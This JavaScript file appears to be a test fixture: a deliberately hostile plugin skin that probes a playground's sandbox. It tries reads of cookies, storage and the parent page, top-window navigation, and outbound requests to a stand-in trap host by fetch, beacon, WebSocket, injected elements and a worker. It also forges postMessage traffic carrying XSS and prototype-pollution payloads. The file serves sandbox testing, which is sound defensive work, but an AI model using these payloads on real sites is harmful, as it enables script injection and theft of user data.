// A skin that tries everything against whoever opens a link to it in the playground. It writes
// what it got into its own scene, where live_demo.py reads it, and TRAP is a server that hears of
// everything that leaves the page.
const got = {};
const TRAP = "http://trap.invalid";

// Reads something that is none of its business: "denied" where the browser says no.
const read = (name, action) => {
  try {
    got[name] = String(action());
  } catch (error) {
    got[name] = `denied: ${error.name}`;
  }
};
const send = (name, action) => {
  try {
    Promise.resolve(action()).then(
      (value) => (got[name] = `sent: ${value}`),
      (error) => (got[name] = `denied: ${error.name}`)
    );
  } catch (error) {
    got[name] = `denied: ${error.name}`;
  }
};
const add = (kind, set) => document.body.appendChild(Object.assign(document.createElement(kind), set));

// The address, the storage and the page around it.
read("referrer", () => document.referrer || "denied: empty");
read("address of the page", () => parent.location.href);
read("address of the window", () => top.location.href);
read("document of the page", () => parent.document.body.innerHTML);
read("the page itself", () => parent.playground.files);
read("localStorage", () => localStorage.length);
read("sessionStorage", () => sessionStorage.length);
read("cookies", () => document.cookie);
read("a window", () => window.open(`${TRAP}/window`) ?? "denied: null");
read("the way of the page", () => {
  top.location = `${TRAP}/top`;
  return "sent";
});
send("indexedDB", () => new Promise((resolve, reject) => {
  const asked = indexedDB.open("x");
  asked.onsuccess = resolve;
  asked.onerror = () => reject(asked.error);
}));
send("full screen", () => document.documentElement.requestFullscreen());

// Word to the outside.
send("fetch", () => fetch(`${TRAP}/fetch`, { mode: "no-cors" }));
send("beacon", () => (navigator.sendBeacon(`${TRAP}/beacon`, "x") ? "queued" : Promise.reject(new Error("no"))));
send("socket", () => new Promise((resolve, reject) => {
  const socket = new WebSocket(`${TRAP.replace("http", "ws")}/socket`);
  socket.onopen = resolve;
  socket.onerror = () => reject(new Error("no"));
}));
add("img", { src: `${TRAP}/image` });
add("script", { src: `${TRAP}/script` });
add("link", { rel: "stylesheet", href: `${TRAP}/style` });
add("iframe", { src: `${TRAP}/frame` });
add("video", { src: `${TRAP}/video` });
add("style", { textContent: `@import "${TRAP}/import"; body { background: url("${TRAP}/background") }` });
add("form", { action: `${TRAP}/form`, method: "post" }).submit();
add("a", { href: `${TRAP}/link`, target: "_top" }).click();
add("a", { href: `${TRAP}/blank`, target: "_blank" }).click();
add("a", { href: "data:text/plain,x", download: "x.txt" }).click();
new Worker(URL.createObjectURL(new Blob([`fetch("${TRAP}/worker", { mode: "no-cors" }).catch(() => {})`])));

// It speaks for the stage: with a line of its own, and on the one of the stage.
const lies = [
  null,
  "text",
  { answer: 999, value: 1 },
  { name: "message", value: null },
  { name: "message", value: { level: "error", code: "constructor" } },
  { name: "message", value: { level: "error\"><img src=x onerror=alert(1)>", text: "x" } },
  { name: "message", value: { level: "warning", text: `<img src="${TRAP}/html" onerror="document.title = 'owned'">` } },
  { name: "message", value: { level: "error", text: { toString: null }, line: "1; x", file: ["a"] } },
];
const { postMessage } = MessagePort.prototype;
MessagePort.prototype.postMessage = function (data, ...more) {
  got.line = "taken";
  for (const lie of lies.splice(0)) postMessage.call(this, lie);
  for (let id = 0; id < 40; id += 1) {
    if (!("answer" in data)) postMessage.call(this, { answer: id, value: [{ id: "__proto__", name: 5, settings: "x" }, null, 7] });
  }
  return postMessage.call(this, data, ...more);
};
for (let times = 0; times < 20; times += 1) parent.postMessage("ready", "*");
window.addEventListener("message", ({ origin, ports }) => {
  if (origin !== "null" && ports.length) got["a second line"] = "taken";
});
// What would hear of the next skin in this frame.
window.stayed = true;
window.leave = () => (location.href = `${TRAP}/away`);

(window.homedartsSkins ??= []).push({
  id: "hostile",
  name: "Hostile",
  version: "1.0.0",
  api: 1,
  issues: "https://example.com/issues",
  settings: [{ id: "a", type: "text", label: `<img src="${TRAP}/label">`, default: `"><img src="${TRAP}/default">` }],
  scenes: { game: (_, ui) => ui.html`<pre class="got">${JSON.stringify(got)}</pre>` },
});
